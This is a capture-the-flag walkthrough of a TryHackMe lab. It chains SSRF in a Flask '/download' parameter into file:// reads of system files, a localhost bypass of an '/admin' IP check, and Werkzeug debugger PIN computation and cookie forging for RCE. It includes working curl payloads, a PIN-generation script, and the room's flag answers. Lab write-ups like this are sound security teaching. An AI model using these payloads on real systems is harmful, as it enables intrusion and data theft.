# Plant Photographer CTF — Full Walkthrough

> **Target:** `10.49.129.131`
> **Platform:** TryHackMe
> **Service:** Werkzeug 0.16.0 / Python 3.10.7 (Flask, Docker container)
> **Vulnerabilities:** Source disclosure, SSRF, localhost-auth bypass, Werkzeug debugger RCE
> **Difficulty:** Hard

Your friend, a botanist/photographer named **Jay Green**, built a portfolio site from
scratch and asked you to review it. It was *not* built with best practices in mind.

---

## Table of Contents

1. [Answers (Spoilers)](#1-answers-spoilers)
2. [Reconnaissance](#2-reconnaissance)
3. [Directory Enumeration](#3-directory-enumeration)
4. [Flag 1 — API Key (Debug Traceback Disclosure)](#4-flag-1--api-key-debug-traceback-disclosure)
5. [Arbitrary File Read via `file://` SSRF](#5-arbitrary-file-read-via-file-ssrf)
6. [Flag 2 — SSRF Localhost Bypass on `/admin`](#6-flag-2--ssrf-localhost-bypass-on-admin)
7. [Flag 3 — Text File in the Web Directory](#7-flag-3--text-file-in-the-web-directory)
8. [Bonus — Werkzeug PIN to RCE](#8-bonus--werkzeug-pin-to-rce)
9. [Vulnerability Summary & Remediation](#9-vulnerability-summary--remediation)
10. [Kill-Chain Summary](#10-kill-chain-summary)

---

## 1. Answers (Spoilers)

| # | Question | Flag |
|---|----------|------|
| 1 | API key used to retrieve files from the secure storage service | `THM{Hello_Im_just_an_API_key}` |
| 2 | Flag in the admin section | `THM{c4n_i_haz_flagz_plz?}` |
| 3 | Flag stored in a text file in the web directory | `THM{SSRF2RCE_2_1337_4_M3}` |

---

## 2. Reconnaissance

```bash
nmap -Pn -p- --min-rate 1000 10.49.129.131
```

| Port | State | Service |
|------|-------|---------|
| 22 | open | SSH |
| 80 | open | HTTP — `Werkzeug/0.16.0 Python/3.10.7` |

> **Red flag #1:** A *development* WSGI server (Werkzeug) is exposed in production.
> If `debug=True`, the interactive debugger (and RCE) may be reachable.

Browsing `http://10.49.129.131/` shows the portfolio. In the page source:

```html
<a href="/download?server=secure-file-storage.com:8087&id=75482342">Download Resume</a>
<a href="/admin">Admin Area</a>
```

The `server` parameter is fully user-controlled and passed to the backend — a classic
**SSRF** smell.

---

## 3. Directory Enumeration

```bash
gobuster dir -u http://10.49.129.131/ -w /usr/share/wordlists/dirb/common.txt
```

```
/admin     (Status: 200)
/console   (Status: 200)
/download  (Status: 200)
```

- `/admin`   → `Admin interface only available from localhost!!!`
- `/console` → exposed **Werkzeug interactive debugger** (PIN-locked → RCE)
- `/download`→ SSRF vector

---

## 4. Flag 1 — API Key (Debug Traceback Disclosure)

`/download` builds a URL server-side with `pycurl`. Because `debug=True`, triggering any
error dumps the full traceback **and the application source**.

```bash
curl "http://10.49.129.131/download?server=localhost:80&id=1"
```

Leaked source (`/usr/src/app/app.py`):

```python
@app.route("/download")
def download():
    file_id = request.args.get('id','')
    server = request.args.get('server','')
    if file_id!='':
        filename = str(int(file_id)) + '.pdf'
        response_buf = BytesIO()
        crl = pycurl.Curl()
        crl.setopt(crl.URL, server + '/public-docs-k057230990384293/' + filename)
        crl.setopt(crl.WRITEDATA, response_buf)
        crl.setopt(crl.HTTPHEADER, ['X-API-KEY: THM{Hello_Im_just_an_API_key}'])
        crl.perform()
        ...
```

> **Flag 1:** `THM{Hello_Im_just_an_API_key}`

**Why it works:** a hardcoded secret in source + verbose exceptions leaking source code.
The key is also readable directly (see next section):

```bash
curl "http://10.49.129.131/download?server=file:///usr/src/app/app.py%23&id=1"
```

---

## 5. Arbitrary File Read via `file://` SSRF

The `server` parameter accepts **any protocol**, including `file://`. A fixed path
(`/public-docs-k057230990384293/<id>.pdf`) is appended, so URL-encode `#` as `%23` to
truncate everything after it.

```bash
# app.py source
curl "http://10.49.129.131/download?server=file:///usr/src/app/app.py%23&id=1"

# docker container id
curl "http://10.49.129.131/download?server=file:///proc/self/cgroup%23&id=1"

# MAC address
curl "http://10.49.129.131/download?server=file:///sys/class/net/eth0/address%23&id=1"

# boot id
curl "http://10.49.129.131/download?server=file:///proc/sys/kernel/random/boot_id%23&id=1"
```

The `Dockerfile` reveals the internal mapping:

```dockerfile
RUN echo 127.0.0.1 secure-file-storage.com >> /etc/hosts
```

So `secure-file-storage.com:8087` is actually **the application itself** (`0.0.0.0:8087`).

---

## 6. Flag 2 — SSRF Localhost Bypass on `/admin`

Admin source:

```python
@app.route("/admin")
def admin():
    if request.remote_addr == '127.0.0.1':
        return send_from_directory('private-docs', 'flag.pdf')
    return "Admin interface only available from localhost!!!"
```

The authorization check is **purely IP-based**. Make the server call *itself* from
localhost (the app listens on `0.0.0.0:8087`), using `%23` to cut off the appended path:

```bash
curl "http://10.49.129.131/download?server=http://127.0.0.1:8087/admin%23&id=1" -o flag.pdf
pdftotext flag.pdf -
```

> **Flag 2:** `THM{c4n_i_haz_flagz_plz?}`

**Why it works:** an SSRF-able service inherently trusts requests from itself, so
`remote_addr == '127.0.0.1'` is trivially satisfied.

---

## 7. Flag 3 — Text File in the Web Directory

`app.py` runs with the debugger enabled:

```python
if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8087, debug=True)
```

The flag is a text file in the web root. Read it with the same `file://` SSRF primitive:

```bash
curl "http://10.49.129.131/download?server=file:///usr/src/app/flag-982374827648721338.txt%23&id=1"
```

> **Flag 3:** `THM{SSRF2RCE_2_1337_4_M3}`

If the filename isn't known, the intended route is to get **RCE via the exposed Werkzeug
console** and run `find` / `cat` (see below).

---

## 8. Bonus — Werkzeug PIN to RCE

`debug=True` exposes `/console`. It is PIN-protected, but the PIN is **computable** from
system metadata we already leaked via SSRF (Werkzeug 0.16 algorithm: MD5 of public bits +
private bits).

**Public bits**

- username: `root`
- modname: `flask.app`
- app name: `Flask`
- module path: `/usr/local/lib/python3.10/site-packages/flask/app.py`

**Private bits**

- `uuid.getnode()` from MAC `02:42:ac:14:00:02` → `2485377892354`
- machine id = docker cgroup id `77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca`

**Compute the PIN:**

```python
import hashlib
from itertools import chain

public = [
    "root",
    "flask.app",
    "Flask",
    "/usr/local/lib/python3.10/site-packages/flask/app.py",
]
private = [
    "2485377892354",
    "77c09e05c4a947224997c3baa49e5edf161fd116568e90a28a60fca6fde049ca",
]

h = hashlib.md5()
for bit in chain(public, private):
    h.update(bit.encode())
h.update(b"cookiesalt")

num = ("%09d" % int(h.hexdigest(), 16))[:9]
pin = "-".join(num[i:i+3] for i in range(0, len(num), 3))
print(pin)
```

**Authenticate and execute:**

```bash
curl "http://10.49.129.131/console?__debugger__=yes&cmd=pinauth&pin=<PIN>&s=<SECRET>"
# then evaluate code in the console, running as root inside the container:
#   find / -name 'flag*' 2>/dev/null
#   cat /usr/src/app/flag-*.txt
```

> **Cookie forging note:** `check_pin_trust` accepts a client-supplied cookie
> `__wzd<md5[:20]> = <timestamp>|<sha1(pin+"shittysalt")[:12]>`, so you can skip the
> PIN round-trip and its rate-limit lockout entirely.

---

## 9. Vulnerability Summary & Remediation

| Finding | Impact | Fix |
|---------|--------|-----|
| Hardcoded API key in source | Secret disclosure | Use env vars / secret manager |
| `debug=True` in production | Source disclosure, RCE console | `debug=False`; never expose the Werkzeug debugger |
| SSRF via `server` + `pycurl` | Internal port access, localhost bypass | Allow-list hosts/schemes; block `file://` and metadata IPs |
| IP-based auth on `/admin` | Trivial bypass via SSRF | Real authentication/authorization, not `remote_addr` |
| `file://` allowed in SSRF | Arbitrary file read | Restrict protocols; drop host FS access in the worker |
| Predictable Werkzeug PIN | RCE as root | Disable debugger; set random `WERKZEUG_DEBUG_PIN` |

---

## 10. Kill-Chain Summary

```
Recon (Werkzeug :80)
  └─> /download SSRF (pycurl, user-controlled `server`)
        ├─> Debug traceback leaks app.py ........ Flag 1 (API key)
        ├─> file:// read (cgroup, MAC, boot_id, app.py, Dockerfile)
        ├─> SSRF to http://127.0.0.1:8087/admin .. Flag 2 (flag.pdf)
        └─> Compute Werkzeug PIN / forge cookie
              └─> /console RCE (root in container)
                    └─> cat /usr/src/app/flag-*.txt ... Flag 3
```

**Key takeaway:** one unrestricted user-controlled URL parameter (`server`) chains into
information disclosure, auth bypass, arbitrary file read, and eventually remote code
execution — all because debug mode was left on and input was never validated.
